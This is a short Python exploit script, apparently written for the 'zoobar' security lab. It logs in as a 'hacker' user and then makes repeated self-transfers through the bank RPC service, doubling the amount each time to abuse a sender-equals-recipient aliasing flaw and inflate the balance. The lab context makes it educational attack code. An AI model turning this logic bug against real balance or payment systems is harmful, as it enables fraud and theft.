import sys
sys.path.append('zoobar')
import rpclib

# Connect to auth and login
auth = rpclib.client_connect('/authsvc/sock')
token = auth.call('login', username='hacker', password='12')

if not token:
    print("[-] Login failed. Ensure 'hacker' with password '12' exists.")
    sys.exit(1)

print("[+] Logged in successfully. Token:", token)

# Connect to bank
bank = rpclib.client_connect('/banksvc/sock')

# Loop to exponentially print money using the aliasing flaw!
# We start with 10 (assuming they have at least 10) and double it each time.
current_transfer_amount = 10

for i in range(20): # 2^20 * 10 is > 10,000,000
    try:
        bank.call('transfer', sender='hacker', recipient='hacker', zoobars=current_transfer_amount, token='hacker#'+token)
        print(f"[+] Successfully printed {current_transfer_amount} zoobars!")
        current_transfer_amount *= 2 # Double the amount for the next transfer
    except Exception as e:
        print(f"[-] Transfer of {current_transfer_amount} failed. You might not have enough balance to trigger the exponential growth yet, or hit a limit.")
        break

print("[+] Money printing complete!")
